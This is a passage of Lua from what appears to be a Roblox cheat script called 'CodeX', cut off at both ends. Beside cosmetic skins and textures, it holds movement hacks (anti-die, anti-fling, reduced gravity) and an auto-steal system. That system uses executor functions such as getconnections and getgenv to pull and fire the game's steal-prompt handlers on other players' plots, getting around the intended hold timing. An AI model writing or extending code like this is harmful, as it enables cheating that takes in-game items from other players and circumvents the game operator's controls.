    emitter.Speed=NumberRange.new(.2,1.1);emitter.SpreadAngle=Vector2.new(25,25)
    emitter.Size=NumberSequence.new({
        NumberSequenceKeypoint.new(0,.16),
        NumberSequenceKeypoint.new(1,0)
    })
    emitter.LightEmission=1
end

local function bindCodeXBatSwingSound(bat,handle,soundId,volume,pitch)
    local sound=Instance.new("Sound",handle)
    sound.Name="CodeXBatSwingSound";sound.SoundId=soundId
    sound.Volume=volume or 1;sound.PlaybackSpeed=pitch or 1
    codexBatSwingConnection=bat.Activated:Connect(function()
        sound.TimePosition=0
        sound:Play()
    end)
end

local function addCodeXBatPart(model,handle,name,size,offset,color,material)
    local part=Instance.new("Part")
    part.Name=name;part.Size=size;part.Color=color;part.Material=material or Enum.Material.Neon
    part.TopSurface=Enum.SurfaceType.Smooth;part.BottomSurface=Enum.SurfaceType.Smooth
    part.Anchored=false;part.CanCollide=false;part.CanTouch=false;part.CanQuery=false
    part.CastShadow=false;part.Massless=true;part.CFrame=handle.CFrame*offset;part.Parent=model
    local weld=Instance.new("WeldConstraint",part);weld.Part0=handle;weld.Part1=part
    return part
end

BatSkinEffects=BatSkinEffects or {}
function BatSkinEffects.loadCatalog(model,bat,handle,assetId,skinName)
    local ok,objects=pcall(function()
        return game:GetObjects("rbxassetid://"..assetId)
    end)
    if not ok or type(objects)~="table" then
        warn("[CodeX] Unable to load the "..skinName.." catalog asset "..assetId)
        return nil
    end
    local sourceHandle=nil
    local sourceTool=nil
    for _,object in ipairs(objects) do
        local tool=object:IsA("Tool") and object or object:FindFirstChildWhichIsA("Tool",true)
        local candidate=tool and tool:FindFirstChild("Handle")
        if not candidate then
            candidate=object:IsA("BasePart") and object or object:FindFirstChildWhichIsA("BasePart",true)
        end
        if candidate and candidate:IsA("BasePart") then
            sourceHandle=candidate;sourceTool=tool
            break
        end
    end
    if not sourceHandle then
        for _,object in ipairs(objects) do object:Destroy() end
        warn("[CodeX] The "..skinName.." catalog asset has no usable handle")
        return nil
    end
    local weapon=sourceHandle:Clone()
    weapon.Name=skinName:gsub("%s","").."CatalogMesh"
    for _,item in ipairs(weapon:GetDescendants()) do
        if item:IsA("Script") or item:IsA("LocalScript") or item:IsA("ModuleScript")
            or item:IsA("JointInstance") or item:IsA("WeldConstraint") then
            item:Destroy()
        end
    end
    weapon:BreakJoints()
    weapon.Anchored=false;weapon.CanCollide=false;weapon.CanTouch=false;weapon.CanQuery=false
    weapon.CastShadow=false;weapon.Massless=true
    local gripOffset=CFrame.new()
    if sourceTool then
        gripOffset=bat.Grip*sourceTool.Grip:Inverse()
    end
    weapon.CFrame=handle.CFrame*gripOffset
    weapon.Parent=model
    local weld=Instance.new("WeldConstraint",weapon);weld.Part0=handle;weld.Part1=weapon
    for _,object in ipairs(objects) do object:Destroy() end
    return weapon
end

function BatSkinEffects.addGlow(model,weapon,colorA,colorB)
    local highlight=Instance.new("Highlight")
    highlight.Name="CodeXWeaponGlow";highlight.Adornee=weapon
    highlight.FillColor=colorA;highlight.FillTransparency=.48
    highlight.OutlineColor=colorB;highlight.OutlineTransparency=0
    highlight.DepthMode=Enum.HighlightDepthMode.AlwaysOnTop;highlight.Parent=model
    local light=Instance.new("PointLight")
    light.Name="CodeXWeaponLight";light.Color=colorA
    light.Range=13;light.Brightness=2.4;light.Shadows=false;light.Parent=weapon
    addCodeXBatTrail(weapon,colorB,colorA)
    addCodeXBatParticles(weapon,colorB,colorA)
end

local function applyCodeXBatSkin(skinName,character)
    codexBatSkin=skinName or "NONE"
    local availableSkins={
        ["NONE"]=true,["GALAXY"]=true,["BLACK SWORD"]=true,
        ["CODEX KATANA"]=true,["FROST SWORD"]=true,["CODEX KNIFE"]=true,
        ["GREEN SWORD"]=true
    }
    if not availableSkins[codexBatSkin] then codexBatSkin="NONE" end
    clearCodeXBatSkin(character)
    if codexBatSkin=="NONE" then return end
    local bat=findCodeXBat(character)
    local handle=bat and bat:FindFirstChild("Handle")
    if not handle or not handle:IsA("BasePart") then return end
    handle.LocalTransparencyModifier=1
    local model=Instance.new("Model",bat);model.Name=codexBatSkinFolderName
    local dark=Color3.fromRGB(12,12,16)
    if codexBatSkin=="GALAXY" then
        local grip=addCodeXBatPart(model,handle,"CosmicGrip",Vector3.new(.28,1.25,.28),CFrame.new(0,-.72,0),Color3.fromRGB(9,5,20),Enum.Material.Metal)
        local core=addCodeXBatPart(model,handle,"NebulaCore",Vector3.new(.62,3.15,.62),CFrame.new(0,1.15,0),Color3.fromRGB(91,22,190),Enum.Material.Neon)
        local star=addCodeXBatPart(model,handle,"StarCore",Vector3.new(.28,2.8,.28),CFrame.new(0,1.15,0),Color3.fromRGB(212,105,255),Enum.Material.Neon)
        addCodeXBatPart(model,handle,"CosmicRingA",Vector3.new(1.05,.12,1.05),CFrame.new(0,.25,0),Color3.fromRGB(180,55,255),Enum.Material.Neon)
        addCodeXBatPart(model,handle,"CosmicRingB",Vector3.new(1.15,.12,1.15),CFrame.new(0,1.65,0),Color3.fromRGB(118,32,255),Enum.Material.Neon)
        addCodeXBatTrail(core,Color3.fromRGB(225,105,255),Color3.fromRGB(99,25,255))
        addCodeXBatParticles(star,Color3.fromRGB(255,210,255),Color3.fromRGB(126,35,255))
        local light=Instance.new("PointLight",core);light.Color=Color3.fromRGB(174,55,255);light.Range=15;light.Brightness=2.4
        bindCodeXBatSwingSound(bat,handle,"rbxassetid://9565900407",1,.82)
    elseif codexBatSkin=="BLACK SWORD" then
        local weapon=BatSkinEffects.loadCatalog(model,bat,handle,"77443491","Black Sword")
        if not weapon then handle.LocalTransparencyModifier=0;model:Destroy();return end
        bindCodeXBatSwingSound(bat,handle,"rbxassetid://137964779511233",1.1,.92)
    elseif codexBatSkin=="CODEX KATANA" then
        local weapon=BatSkinEffects.loadCatalog(model,bat,handle,"286526176","CodeX Katana")
        if not weapon then handle.LocalTransparencyModifier=0;model:Destroy();return end
        BatSkinEffects.addGlow(model,weapon,Color3.fromRGB(255,20,20),Color3.fromRGB(255,120,80))
        bindCodeXBatSwingSound(bat,handle,"rbxassetid://111808555599832",1,1.08)
    elseif codexBatSkin=="FROST SWORD" then
        local weapon=BatSkinEffects.loadCatalog(model,bat,handle,"168141301","Frost Sword")
        if not weapon then handle.LocalTransparencyModifier=0;model:Destroy();return end
        BatSkinEffects.addGlow(model,weapon,Color3.fromRGB(35,145,255),Color3.fromRGB(175,235,255))
        bindCodeXBatSwingSound(bat,handle,"rbxasset://sounds/swordslash.wav",.9,1.08)
    elseif codexBatSkin=="CODEX KNIFE" then
        local weapon=BatSkinEffects.loadCatalog(model,bat,handle,"123234673","CodeX Knife")
        if not weapon then handle.LocalTransparencyModifier=0;model:Destroy();return end
        bindCodeXBatSwingSound(bat,handle,"rbxassetid://12222216",1,1.18)
    elseif codexBatSkin=="GREEN SWORD" then
        local weapon=BatSkinEffects.loadCatalog(model,bat,handle,"483308034","Green Sword")
        if not weapon then handle.LocalTransparencyModifier=0;model:Destroy();return end
        BatSkinEffects.addGlow(model,weapon,Color3.fromRGB(35,255,75),Color3.fromRGB(165,255,105))
        bindCodeXBatSwingSound(bat,handle,"rbxassetid://111808555599832",1,1.08)
    end
end

local MINECRAFT_TEXTURES={
    Slate="rbxassetid://8676746437",Grass="rbxassetid://9267183930",
    Sand="rbxassetid://12624140843",Wood="rbxassetid://3258599312",
    Brick="rbxassetid://10777285622",Concrete="rbxassetid://15622710576",
    CorrodedMetal="rbxassetid://7861269583",Metal="rbxassetid://12165061309",
    WoodPlanks="rbxassetid://8676581022"
}
local MINECRAFT_WHITE=Color3.fromRGB(254,253,255)

local function applyMinecraftTexture(part)
    if not minecraftTexturesEnabled or not part:IsA("BasePart") or part.Transparency>=.8 then return end
    if part.Material==Enum.Material.Glass or part.Material==Enum.Material.ForceField or minecraftRestores[part] then return end
    local textureId=MINECRAFT_TEXTURES[part.Material.Name]
    if not textureId and part.Color~=MINECRAFT_WHITE then return end
    minecraftRestores[part]={Color=part.Color,Material=part.Material}
    part.Color=MINECRAFT_WHITE
    part.Material=Enum.Material.SmoothPlastic
    if textureId then
        local texture=Instance.new("Texture")
        texture.Name="CodeXMinecraftTexture"
        texture.Texture=textureId
        texture.Face=Enum.NormalId.Top
        texture.StudsPerTileU=6
        texture.StudsPerTileV=6
        texture.Parent=part
    end
end

local function setMinecraftTextures(on)
    minecraftTexturesEnabled=on==true
    if minecraftTextureConn then minecraftTextureConn:Disconnect();minecraftTextureConn=nil end
    if minecraftTexturesEnabled then
        for _,obj in ipairs(workspace:GetDescendants()) do applyMinecraftTexture(obj) end
        minecraftTextureConn=workspace.DescendantAdded:Connect(function(obj)
            task.defer(function() applyMinecraftTexture(obj) end)
        end)
    else
        for part,data in pairs(minecraftRestores) do
            if part and part.Parent then
                pcall(function()
                    part.Color=data.Color
                    part.Material=data.Material
                    for _,child in ipairs(part:GetChildren()) do
                        if child:IsA("Texture") and child.Name=="CodeXMinecraftTexture" then child:Destroy() end
                    end
                end)
            end
            minecraftRestores[part]=nil
        end
    end
end
_G.__CODEX_MINECRAFT_TEARDOWN=function()
    setMinecraftTextures(false)
end

stopAntiDie=function()
    antiDieEnabled=false
    AntiDie.enabled=false
    if AntiDie.charConn then pcall(function() AntiDie.charConn:Disconnect() end);AntiDie.charConn=nil end
    local hum=AntiDie.humanoid
    antiDieDisconnectHumanoid()
    if hum and hum.Parent then
        pcall(function()
            hum.BreakJointsOnDeath=AntiDie.breakJointsWas~=nil and AntiDie.breakJointsWas or true
            hum:SetStateEnabled(Enum.HumanoidStateType.Dead,AntiDie.deadStateWasEnabled~=nil and AntiDie.deadStateWasEnabled or true)
        end)
    end
    AntiDie.deadStateWasEnabled=nil
    AntiDie.breakJointsWas=nil
end
_G.__CODEX_ANTIDIE_TEARDOWN=function()
    stopAntiDie()
end

local AntiFling={enabled=false,velocityThreshold=ANTI_FLING_THRESHOLD}
local function stabilizeAntiFlingRoot(root)
    if not root or not root.Parent then return end
    local velocity
    local ok=pcall(function() velocity=root.AssemblyLinearVelocity end)
    if not ok or typeof(velocity)~="Vector3" then
        local legacyOk
        legacyOk,velocity=pcall(function() return root.Velocity end)
        if not legacyOk or typeof(velocity)~="Vector3" then return end
    end
    if velocity.Magnitude<=AntiFling.velocityThreshold then return end
    local stabilized=Vector3.new(0,velocity.Y,0)
    pcall(function() root.AssemblyLinearVelocity=stabilized end)
    pcall(function() root.AssemblyAngularVelocity=Vector3.zero end)
    pcall(function() root.Velocity=stabilized end)
    pcall(function() root.RotVelocity=Vector3.zero end)
end
startAntiFling=function()
    antiFlingEnabled=true
    AntiFling.enabled=true
    if Conns.antiFling then pcall(function() Conns.antiFling:Disconnect() end) end
    Conns.antiFling=RunService.Heartbeat:Connect(function()
        if not AntiFling.enabled then return end
        local char=LP.Character
        local root=char and char:FindFirstChild("HumanoidRootPart")
        stabilizeAntiFlingRoot(root)
    end)
end

stopAntiFling=function()
    antiFlingEnabled=false
    AntiFling.enabled=false
    if Conns.antiFling then pcall(function() Conns.antiFling:Disconnect() end);Conns.antiFling=nil end
end
_G.__CODEX_ANTIFLING_TEARDOWN=function()
    stopAntiFling()
end

-- 22s Galaxy Gravity.  A world-space VectorForce reduces effective gravity,
-- while jump power and held-space mini hops track the selected percentage.
local Galaxy={force=nil,attachment=nil,heartbeat=nil,inputBegan=nil,inputEnded=nil,charConn=nil,spaceHeld=false,lastHopTime=0,originalJumpPower=50,capturedHumanoid=nil}
local function destroyGalaxyForce()
    if Galaxy.force then pcall(function() Galaxy.force:Destroy() end);Galaxy.force=nil end
    if Galaxy.attachment then pcall(function() Galaxy.attachment:Destroy() end);Galaxy.attachment=nil end
end
local function captureGalaxyJumpPower(char)
    char=char or LP.Character
    local hum=char and char:FindFirstChildOfClass("Humanoid")
    if hum and hum~=Galaxy.capturedHumanoid and hum.JumpPower>0 then
        Galaxy.originalJumpPower=hum.JumpPower
        Galaxy.capturedHumanoid=hum
    end
end
local function setupGalaxyForce(char)
    destroyGalaxyForce()
    char=char or LP.Character
    local root=char and (char:FindFirstChild("HumanoidRootPart") or char:WaitForChild("HumanoidRootPart",3))
    if not root or not galaxyEnabled then return end
    Galaxy.attachment=Instance.new("Attachment")
    Galaxy.attachment.Name="CodeXGalaxyAttachment"
    Galaxy.attachment.Parent=root
    Galaxy.force=Instance.new("VectorForce")
    Galaxy.force.Name="CodeXGalaxyForce"
    Galaxy.force.Attachment0=Galaxy.attachment
    Galaxy.force.ApplyAtCenterOfMass=true
    Galaxy.force.RelativeTo=Enum.ActuatorRelativeTo.World
    Galaxy.force.Force=Vector3.zero
    Galaxy.force.Parent=root
end
local function updateGalaxyForce()
    if not galaxyEnabled or not Galaxy.force then return end
    if antiRagdollEnabled and antiRagdollMode=="Splat" and workspace:GetServerTimeNow()<ragdollMovementLockUntil then
        Galaxy.force.Force=Vector3.zero
        return
    end
    local char=LP.Character
    if not char then return end
    local mass=0
    for _,part in ipairs(char:GetDescendants()) do
        if part:IsA("BasePart") then mass=mass+part:GetMass() end
    end
    local targetGravity=GALAXY_DEFAULT_GRAVITY*(galaxyGravityPercent/100)
    Galaxy.force.Force=Vector3.new(0,mass*(GALAXY_DEFAULT_GRAVITY-targetGravity)*.95,0)
end
local function adjustGalaxyJump()
    pcall(function()
        local char=LP.Character
        local hum=char and char:FindFirstChildOfClass("Humanoid")
        if not hum then return end
        if not galaxyEnabled then hum.JumpPower=Galaxy.originalJumpPower;return end
        hum.JumpPower=Galaxy.originalJumpPower*math.sqrt(galaxyGravityPercent/100)
    end)
end
local function doGalaxyMiniHop()
    if not galaxyEnabled or not Galaxy.spaceHeld or tick()-Galaxy.lastHopTime<GALAXY_HOP_COOLDOWN then return end
    if antiRagdollEnabled and antiRagdollMode=="Splat" and workspace:GetServerTimeNow()<ragdollMovementLockUntil then return end
    Galaxy.lastHopTime=tick()
    local char=LP.Character
    local root=char and char:FindFirstChild("HumanoidRootPart")
    local hum=char and char:FindFirstChildOfClass("Humanoid")
    if root and hum and hum.FloorMaterial==Enum.Material.Air then
        local velocity=root.AssemblyLinearVelocity
        root.AssemblyLinearVelocity=Vector3.new(velocity.X,GALAXY_HOP_POWER,velocity.Z)
    end
end
startGalaxy=function()
    if galaxyEnabled and Galaxy.heartbeat then
        setupGalaxyForce(LP.Character)
        adjustGalaxyJump()
        return
    end
    galaxyEnabled=true
    captureGalaxyJumpPower(LP.Character)
    setupGalaxyForce(LP.Character)
    adjustGalaxyJump()
    if Galaxy.heartbeat then Galaxy.heartbeat:Disconnect() end
    Galaxy.heartbeat=RunService.Heartbeat:Connect(function()
        if galaxyEnabled then updateGalaxyForce();doGalaxyMiniHop() end
    end)
    if Galaxy.inputBegan then Galaxy.inputBegan:Disconnect() end
    Galaxy.inputBegan=UIS.InputBegan:Connect(function(input,processed)
        if not processed and input.KeyCode==Enum.KeyCode.Space then Galaxy.spaceHeld=true end
    end)
    if Galaxy.inputEnded then Galaxy.inputEnded:Disconnect() end
    Galaxy.inputEnded=UIS.InputEnded:Connect(function(input)
        if input.KeyCode==Enum.KeyCode.Space then Galaxy.spaceHeld=false end
    end)
    if Galaxy.charConn then Galaxy.charConn:Disconnect() end
    Galaxy.charConn=LP.CharacterAdded:Connect(function(char)
        if not galaxyEnabled then return end
        task.spawn(function()
            task.wait(1)
            if not galaxyEnabled then return end
            captureGalaxyJumpPower(char)
            setupGalaxyForce(char)
            adjustGalaxyJump()
        end)
    end)
end
stopGalaxy=function()
    galaxyEnabled=false
    Galaxy.spaceHeld=false
    for _,key in ipairs({"heartbeat","inputBegan","inputEnded","charConn"}) do
        local conn=Galaxy[key]
        if conn then pcall(function() conn:Disconnect() end);Galaxy[key]=nil end
    end
    destroyGalaxyForce()
    adjustGalaxyJump()
    Galaxy.capturedHumanoid=nil
end
_G.__CODEX_GALAXY_TEARDOWN=function()
    stopGalaxy()
end

-- Anti E01: watches for the carry transition and shows the same short
-- stay-out / clear window used by the supplied CodeXCC logic.
do
    local e01={monitor=nil,timer=nil,billboard=nil,wasCarrying=false,elapsed=0,duration=3}
    local function isCarryingForE01()
        local char=LP.Character;if not char then return false end
        for _,child in ipairs(char:GetChildren()) do
            local name=child.Name:lower()
            if name:find("brainrot") or name:find("brain") or name:find("animal") or name:find("carry") or name:find("stolen") or name:find("held") or name:find("steal") then return true end
        end
        for attribute,value in pairs(char:GetAttributes()) do
            local name=attribute:lower()
            if (name:find("carrying") or name:find("carry") or name:find("stealing") or name:find("isstealing") or name:find("hasbrainrot")) and value==true then return true end
        end
        local hum=char:FindFirstChildOfClass("Humanoid")
        return hum and hum.WalkSpeed>0 and hum.WalkSpeed<=25 and hum.WalkSpeed~=16 or false
    end
    local function clearE01Timer()
        if e01.timer then e01.timer:Disconnect();e01.timer=nil end
        if e01.billboard then e01.billboard:Destroy();e01.billboard=nil end
    end
    local function makeE01Billboard()
        local char=LP.Character;local head=char and char:FindFirstChild("Head")
        if not head then return end
        local old=head:FindFirstChild("CodeXCCAntiE01");if old then old:Destroy() end
        local bb=Instance.new("BillboardGui",head)
        bb.Name="CodeXCCAntiE01";bb.Adornee=head;bb.Size=UDim2.fromOffset(190,30)
        bb.StudsOffset=Vector3.new(0,3.65,0);bb.AlwaysOnTop=true;bb.LightInfluence=0;bb.MaxDistance=80;bb.DistanceStep=0;bb.ResetOnSpawn=false
        local card=Instance.new("Frame",bb);card.Size=UDim2.fromScale(1,1);card.BackgroundColor3=Color3.fromRGB(10,8,10);card.BackgroundTransparency=.08;card.BorderSizePixel=0
        Instance.new("UICorner",card).CornerRadius=UDim.new(0,7)
        local stroke=Instance.new("UIStroke",card);stroke.Color=_GACC.accent;stroke.Thickness=1.5;stroke.Transparency=.06
        local label=Instance.new("TextLabel",card);label.Size=UDim2.new(1,-10,1,0);label.Position=UDim2.new(0,5,0,0);label.BackgroundTransparency=1
        label.Font=Enum.Font.GothamBold;label.TextSize=11;label.TextColor3=Color3.fromRGB(255,235,235);label.TextStrokeColor3=Color3.fromRGB(0,0,0);label.TextStrokeTransparency=.35
        label.TextXAlignment=Enum.TextXAlignment.Center;label.TextYAlignment=Enum.TextYAlignment.Center
        e01.billboard=bb
        return bb,label,stroke
    end
    local function beginE01Countdown()
        clearE01Timer()
        local bb,label,stroke=makeE01Billboard();if not bb then return end
        local started=tick()
        e01.timer=RunService.Heartbeat:Connect(function()
            if not bb.Parent then clearE01Timer();return end
            local remaining=math.max(0,e01.duration-(tick()-started))
            if remaining>0 then
                label.Text=string.format("E01 WARNING • STAY OUT • %.2fs",remaining)
                label.TextColor3=_GACC.accent
                stroke.Color=_GACC.accent
                return
            end
            e01.timer:Disconnect();e01.timer=nil
            label.Text="E01 CLEAR • STEAL NOW";label.TextColor3=Color3.fromRGB(90,255,145);stroke.Color=Color3.fromRGB(0,255,110)
            task.delay(3,function() if e01.billboard==bb then clearE01Timer() end end)
        end)
    end
    startAntiE01=function()
        antiE01Enabled=true
        if e01.monitor then return end
        e01.wasCarrying=false;e01.elapsed=0
        e01.monitor=RunService.Heartbeat:Connect(function(dt)
            if not antiE01Enabled then return end
            e01.elapsed=e01.elapsed+dt;if e01.elapsed<.1 then return end;e01.elapsed=0
            local carrying=isCarryingForE01()
            if not e01.wasCarrying and carrying then beginE01Countdown() end
            e01.wasCarrying=carrying
        end)
    end
    stopAntiE01=function()
        antiE01Enabled=false
        if e01.monitor then e01.monitor:Disconnect();e01.monitor=nil end
        e01.wasCarrying=false;clearE01Timer()
    end
end

local function isRagdollState(hum)
    if not hum then return true end;local st=hum:GetState()
    return hum.PlatformStand or st==Enum.HumanoidStateType.Physics or st==Enum.HumanoidStateType.Ragdoll or st==Enum.HumanoidStateType.FallingDown
end

do 
local function isMyPlotByName(plotName)
    local plots=workspace:FindFirstChild("Plots");if not plots then return false end
    local plot=plots:FindFirstChild(plotName);if not plot then return false end
    local sign=plot:FindFirstChild("PlotSign")
    if sign then local yb=sign:FindFirstChild("YourBase");if yb and yb:IsA("BillboardGui") then return yb.Enabled==true end end
    return false
end

isNearPodiumWithPrompt = function()
    local char=LP.Character;local hrpL=char and char:FindFirstChild("HumanoidRootPart");if not hrpL then return false end
    local plots=workspace:FindFirstChild("Plots");if not plots then return false end
    for _,plot in ipairs(plots:GetChildren()) do
        if not isMyPlotByName(plot.Name) then
            local podiums=plot:FindFirstChild("AnimalPodiums")
            if podiums then
                for _,podium in ipairs(podiums:GetChildren()) do
                    local base=podium:FindFirstChild("Base")
                    if base then
                        local sp=base:FindFirstChild("Spawn")
                        if sp then
                            local d=(hrpL.Position-sp.Position).Magnitude
                            if d<=Steal.StealRadius then
                                local att=sp:FindFirstChild("PromptAttachment")
                                if att then
                                    for _,obj in ipairs(att:GetChildren()) do if obj:IsA("ProximityPrompt") and obj.Enabled then return true,d end end
                                end
                            end
                        end
                    end
                end
            end
        end
    end
    return false,math.huge
end

local function findNearestPrompt()
    local char=LP.Character;if not char then return nil end
    local root=char:FindFirstChild("HumanoidRootPart") or char:FindFirstChild("UpperTorso") or char:FindFirstChild("Torso");if not root then return nil end
    local plots=workspace:FindFirstChild("Plots");if not plots then return nil end
    local nearest,nearestName,dist=nil,nil,math.huge
    for _,plot in ipairs(plots:GetChildren()) do
        local sign=plot:FindFirstChild("PlotSign")
        local frame=sign and sign:FindFirstChild("SurfaceGui") and sign.SurfaceGui:FindFirstChild("Frame")
        local ownerLabel=frame and frame:FindFirstChild("TextLabel")
        local owner=ownerLabel and ownerLabel.Text:gsub("'s [Bb]ase$",""):gsub("%s+$","")
        if not isMyPlotByName(plot.Name) and owner~=LP.Name and owner~=LP.DisplayName then
            local pods=plot:FindFirstChild("AnimalPodiums")
            if pods then
                for _,pod in ipairs(pods:GetChildren()) do
                    local base=pod:FindFirstChild("Base");local sp=base and base:FindFirstChild("Spawn")
                    if sp then
                        local d=(sp.Position-root.Position).Magnitude
                        if d<=Steal.StealRadius and dist>d then
                            local att=sp:FindFirstChild("PromptAttachment")
                            local candidate=nil
                            if att then
                                for _,prompt in ipairs(att:GetChildren()) do
                                    if prompt:IsA("ProximityPrompt") and prompt.Enabled and tostring(prompt.ActionText):find("Steal") then candidate=prompt end
                                end
                            end
                            if not candidate then
                                for _,prompt in ipairs(sp:GetDescendants()) do
                                    if prompt:IsA("ProximityPrompt") and prompt.Enabled and tostring(prompt.ActionText):find("Steal") then candidate=prompt;break end
                                end
                            end
                            if candidate then nearest,nearestName,dist=candidate,pod.Name,d end
                        end
                    end
                end
            end
        end
    end
    return nearest,nearestName
end

local function _promptDist(prompt)
    local char=LP.Character
    local root=char and (char:FindFirstChild("HumanoidRootPart") or char:FindFirstChild("UpperTorso") or char:FindFirstChild("Torso"))
    if not root then return math.huge end
    local part=prompt and prompt.Parent
    if part and part:IsA("Attachment") then part=part.Parent end
    if part and part:IsA("BasePart") then return (part.Position-root.Position).Magnitude end
    local ok,worldPosition=pcall(function() return prompt and prompt.Parent and prompt.Parent.WorldPosition end)
    if ok and worldPosition then return (worldPosition-root.Position).Magnitude end
    return math.huge
end

local function _promptSpawnPosition(prompt)
    local parent=prompt and prompt.Parent
    if parent and parent:IsA("Attachment") then parent=parent.Parent end
    if parent and parent:IsA("BasePart") then return parent.Position end
    return nil
end

local function executeSteal(prompt)
    if isStealing then return end
    if not Steal.Data[prompt] then
        Steal.Data[prompt]={hold={},trigger={},ready=true}
        if getconnections then
            for _,c in ipairs(getconnections(prompt.PromptButtonHoldBegan)) do if c.Function then table.insert(Steal.Data[prompt].hold,c.Function) end end
            for _,c in ipairs(getconnections(prompt.Triggered)) do if c.Function then table.insert(Steal.Data[prompt].trigger,c.Function) end end
        end
    end
    local data=Steal.Data[prompt];if not data.ready then return end
    data.ready=false;isStealing=true;stealStartTime=tick()
    task.spawn(function()
        for _,fn in ipairs(data.hold) do task.spawn(fn) end
        local holdStart=stealStartTime
        local paused=false
        -- CodeXCC V3's hold/trigger flow, with the ragdoll gate kept
        -- active during the whole hold and immediately before the fire.
        local duration=getStealModeConfig("normal").holdMax
        while Steal.AutoStealEnabled and stealMode=="normal" and prompt.Parent and tick()-holdStart<duration do
            local hum=LP.Character and LP.Character:FindFirstChildOfClass("Humanoid")
            if ragdollStealTimeEnabled and isRagdollState(hum) then
                ragdollStealPaused=true; paused=true
                local dt=task.wait(); holdStart=holdStart+dt; stealStartTime=holdStart
            else
                if paused then
                    -- Resume from the primed state with only 0.3 seconds left.
                    holdStart=tick()-math.max(duration-.3,0); stealStartTime=holdStart
                    paused=false; ragdollStealPaused=false
                end
                task.wait()
            end
        end
        -- Never send V3's final trigger while ragdolled.  The hold timer is
        -- frozen above, but this last gate also covers a ragdoll that starts
        -- on the exact final frame.
        while Steal.AutoStealEnabled and stealMode=="normal" and prompt.Parent and ragdollStealTimeEnabled do
            local hum=LP.Character and LP.Character:FindFirstChildOfClass("Humanoid")
            if not isRagdollState(hum) then break end
            ragdollStealPaused=true;task.wait()
        end
        ragdollStealPaused=false
        if Steal.AutoStealEnabled and stealMode=="normal" and prompt.Parent then
            for _,fn in ipairs(data.trigger) do task.spawn(fn) end
            if _GACC.autoCarryWatch then _GACC.autoCarryWatch(1.25) end
        end
        data.ready=true;isStealing=false;stealStartTime=nil
    end)
end

-- Semi Insta uses the complete supplied V1 auto-steal flow. The saved preset
-- is the percentage stop point for phase one; the internal hold stays at 1.3s.
local function executeSemiInstaSteal(prompt,podName)
    if isStealing then return end
    if not prompt or not prompt.Parent then return end
    if not Steal.Data[prompt] then
        Steal.Data[prompt]={hold={},trigger={},ready=true}
        if getconnections then
            for _,c in ipairs(getconnections(prompt.PromptButtonHoldBegan)) do
                if c.Function then table.insert(Steal.Data[prompt].hold,c.Function) end
            end
            for _,c in ipairs(getconnections(prompt.Triggered)) do
                if c.Function then table.insert(Steal.Data[prompt].trigger,c.Function) end
            end
        end
    end
    local data=Steal.Data[prompt]
    if not data.ready then return end
    data.ready=false;isStealing=true;stealStartTime=tick()
    local cfg=getStealModeConfig("semiInsta")
    local duration=math.max(tonumber(cfg.duration) or 1.3,.05)
    local stopRatio=SEMI_INSTA_STEAL_PERCENT[cfg.preset] or SEMI_INSTA_STEAL_PERCENT["73"]
    local stopPoint=duration*stopRatio
    local ragdollWaitWindow=3.3
    local ragdollPrimed=false
    semiInstaProgress=0;semiInstaPaused=false
    local function resetSemiInsta()
        data.ready=true
        isStealing=false
        stealStartTime=nil
        semiInstaProgress=0
        semiInstaPaused=false
        ragdollStealPaused=false
        getgenv()._AS_StealProgress=0
    end
    task.spawn(function()
        for _,fn in ipairs(data.hold) do task.spawn(fn) end
        local started=tick()
        while isStealing and Steal.AutoStealEnabled and prompt.Parent do
            local hum=LP.Character and LP.Character:FindFirstChildOfClass("Humanoid")
            if ragdollStealTimeEnabled and isRagdollState(hum) then
                ragdollPrimed=true
                ragdollStealPaused=true
                semiInstaPaused=true
                semiInstaProgress=stopRatio
                getgenv()._AS_StealProgress=stopRatio
                local dt=task.wait()
                started=started+dt
                stealStartTime=started
            else
                if ragdollStealPaused then
                    -- The ragdoll period primes the remaining hold, so recovery
                    -- can trigger immediately when the target is in range.
                    started=tick()-stopPoint
                    stealStartTime=started
                    ragdollStealPaused=false
                    semiInstaPaused=false
                end
                local elapsed=tick()-started
                semiInstaProgress=math.clamp(elapsed/duration,0,stopRatio)
                getgenv()._AS_StealProgress=semiInstaProgress
                if elapsed>=stopPoint then break end
                if _promptDist(prompt)>cfg.radius then break end
                task.wait()
            end
        end
        if not isStealing or not Steal.AutoStealEnabled or not prompt.Parent or _promptDist(prompt)>cfg.radius then
            resetSemiInsta()
            return
        end

        semiInstaProgress=stopRatio
        getgenv()._AS_StealProgress=stopRatio
        semiInstaPaused=true
        local phase2Timeout=ragdollWaitWindow
        local phase2Started=tick()
        while isStealing and Steal.AutoStealEnabled do
            local hum=LP.Character and LP.Character:FindFirstChildOfClass("Humanoid")
            if ragdollStealTimeEnabled and isRagdollState(hum) then
                ragdollPrimed=true
                ragdollStealPaused=true
                semiInstaPaused=true
                semiInstaProgress=stopRatio
                getgenv()._AS_StealProgress=stopRatio
                task.wait()
            else
                ragdollStealPaused=false
                if tick()-phase2Started>=phase2Timeout then
                    resetSemiInsta()
                    task.wait()
                    local nextPrompt,nextName=findNearestPrompt()
                    if nextPrompt and Steal.AutoStealEnabled and stealMode=="semiInsta" then
                        executeSemiInstaSteal(nextPrompt,nextName)
                    end
                    return
                end
                if not prompt.Parent then
                    resetSemiInsta()
                    return
                end
                local distance=_promptDist(prompt)
                if distance<=cfg.fireRadius then break end
                if distance>cfg.radius then
                    resetSemiInsta()
                    return
                end
                task.wait()
            end
        end

        if isStealing and Steal.AutoStealEnabled and prompt.Parent then
            semiInstaPaused=false
            local remaining=math.max(duration-stopPoint,.01)
            local finishStarted=tick()
            while not ragdollPrimed and isStealing and Steal.AutoStealEnabled and prompt.Parent do
                local hum=LP.Character and LP.Character:FindFirstChildOfClass("Humanoid")
                if ragdollStealTimeEnabled and isRagdollState(hum) then
                    ragdollPrimed=true
                    ragdollStealPaused=true
                    semiInstaPaused=true
                    semiInstaProgress=stopRatio
                    getgenv()._AS_StealProgress=stopRatio
                    local dt=task.wait()
                    finishStarted=finishStarted+dt
                else
                    if ragdollStealPaused then
                        finishStarted=tick()
                        ragdollStealPaused=false
                        semiInstaPaused=false
                    end
                    local finishAlpha=math.clamp((tick()-finishStarted)/remaining,0,1)
                    semiInstaProgress=stopRatio+finishAlpha*(1-stopRatio)
                    getgenv()._AS_StealProgress=semiInstaProgress
                    if finishAlpha>=1 then break end
                    task.wait()
                end
            end
            while isStealing and Steal.AutoStealEnabled and prompt.Parent and ragdollStealTimeEnabled do
                local finalHum=LP.Character and LP.Character:FindFirstChildOfClass("Humanoid")
                if not isRagdollState(finalHum) then break end
                ragdollStealPaused=true
